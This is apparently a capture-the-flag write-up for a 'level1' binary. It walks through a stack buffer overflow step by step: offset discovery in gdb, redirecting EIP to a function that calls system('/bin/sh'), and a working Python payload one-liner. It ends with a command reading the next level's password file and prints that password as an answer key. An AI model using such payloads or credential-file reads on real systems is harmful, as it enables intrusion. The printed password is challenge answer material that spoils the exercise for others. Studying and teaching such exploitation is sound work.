# Intro

This guide describes the process used to exploit a buffer overflow vulnerability in the `level1` executable. The procedure relies on dynamic redirection of execution flow by overwriting the instruction pointer stored on the stack.

# Exploit Overview

The `level1` challenge is solved through a stack-based buffer overflow and redirection of the execution flow to an internal function or instruction block that spawns a shell.

The objective is to corrupt the stack layout by writing past the allocated buffer bounds and overwriting the saved return address.

---

# Type of Exploit

## Stack Buffer Overflow (EIP Hijacking)

The vulnerability exploited in this challenge is an unchecked input mechanism that allows data to overwrite adjacent memory regions on the stack.

The binary fails to restrict input bounds, enabling an attacker to overwrite:

- local stack variables
- the saved Frame Pointer (`EBP`)
- the saved Return Address (`EIP`)

By replacing the saved `EIP` with the address of the code block designed to execute `/bin/sh`, the program's intended execution flow is hijacked to grant shell access.

---

# Step by step

## Step 0 – Inspect the Binary's Read-Only Data

The `.rodata` section of the ELF binary should be examined to identify strings that may indicate hidden functionality, system calls, or shell execution paths.

Used command:

```bash
objdump -s -j .rodata ./level1
```

Example output:

```text
Contents of section .rodata:
 8048568 03000000 01000200 476f6f64 2e2e2e20  ........Good...
 8048578 57616974 20776861 743f0a00 2f62696e  Wait what?../bin
 8048588 2f736800                             /sh.
```

The presence of `/bin/sh` confirms that a code path capable of spawning a shell exists within the executable.

---

## Step 1 – Determine the Buffer Offset

The exact distance between the beginning of the user-controlled buffer and the saved Return Address (`EIP`) must be identified.

This offset may be calculated through:

- disassembly analysis
- debugger inspection

// TODO Describe the sizes in seperated step and based on
// 8048486:	83 ec 50             	sub    $0x50,%esp
// 8048489:	8d 44 24 10          	lea    0x10(%esp),%eax
// from the main.


With `gdb` we need to run

```bash
gdb ./level1
```

and inside the debugger

```bash
run <<< $(python -c 'print("A"*76 + "BBBB")')
```

where 76 is an arbitraty number. The aim is to see when the buffer overflows. So we can start with a lower number here and slowly raise it until we reached the buffer size. 

When after executing the command 

```bash
info registers
```

the value `eip            0xb7e45400	0xb7e45400 <__libc_start_main+32>` is visible, the buffer was not yet overwritten. With the multiple `A`'s with 4 times `B` in the input we want to see something like 

```bash
ebp            0x41414141	0x41414141
[...]
eip            0x42424242	0x42424242
```

`41` indicates the `A`'s and `42` the `B`'s of the input. The buffer has a length of 72 bytes, the ebp of 4 bytes and the eip also of 4 bytes.

For this binary, the offset to the instruction pointer is determined to be:

```text
76 bytes
```
This will overwrite the buffer and ebp. Our next goal is now to identify the address that we want to overwrite eip with.

---

## Step 2 – Identify the Target Execution Address

The memory address of the function or instruction sequence responsible for executing `/bin/sh` must be identified through binary analysis.

```bash
objdump -d .rodata level1 
```

gives us all functions. On closer look the `run` function seems to store all necessary information:

```bash
08048444 <run>:
[...]
 8048472:	c7 04 24 84 85 04 08 	movl   $0x8048584,(%esp)
 8048479:	e8 e2 fe ff ff       	call   8048360 <system@plt>
 804847e:	c9                   	leave  
 804847f:	c3                   	ret 
```
We can see that the under Step 0 identyfied `/bin/sh` string is passed to a system call, which will then spawn a shell. So we need to redirect our eip to this function.

The target address for this funtion is:

```text
0x08048444
```

---

## Step 3 – Convert the Address to Little-Endian Format

Because the binary is compiled for the `elf32-i386` architecture, memory addresses must be written in little-endian byte order.

The address:

```text
0x08048444
```

must therefore be represented as:

```text
\x44\x84\x04\x08
```

---

## Step 4 – Construct and Execute the Payload

The exploit payload is constructed using:

- 76 bytes of padding
- followed by the target address in little-endian format

Example payload execution:

```bash
(python -c 'print("A"*76 + "\x44\x84\x04\x08")'; cat) | ./level1
```

---

### Payload Breakdown

| Component | Purpose |
|---|---|
| `"A"*76` | Fills the buffer and overwrites stack data up to EIP |
| `\x44\x84\x04\x08` | Replaces the saved EIP with the target address |
| `cat` | Keeps the input stream open for interactive shell access |

---

### Stack Layout Before Overflow

```text
| Buffer              |
| Saved EBP           |
| Saved Return Address|
```

---

### Stack Layout After Overflow

```text
| AAAAAAAAAAAAAAAA... |
| Overwritten EBP     |
| 0x08048444          |
```

### Program Execution Before Overflow

```text
main()
  -> gets()
  -> return from gets
  -> leave (pops ESP and EBP as a shortcut before returning from a function)
  -> ret
  -> program exits
```

### Program Execution After Overflow

```text
main()
  -> gets()
  -> return from gets
  -> leave (pops ESP and EBP as a shortcut before returning from a function)
  -> ret
  -> jumps to 0x08048444 (run)

run()
  -> executes
  -> pushes 0x8048584 (address of "/bin/sh")
  -> calls system()

system()
  -> /bin/sh starts
```

---

## Step 5 – Retrieve the Password

After successful exploitation, a shell is spawned with elevated execution context.

The password for the next level may then be retrieved.


```bash
cat /home/user/level2/.pass
```

The password should then be recorded for use in the next level.

# Why the Exploit Works

The exploit succeeds because the program:

- does not validate input length
- stores user input on the stack
- allows memory corruption beyond buffer boundaries
- lacks stack protection mechanisms

# Password

```text
53a4a712787f40ec66c3c26c1f4b164dcad5552b038bb0addd69bf5bf6fa8e77
```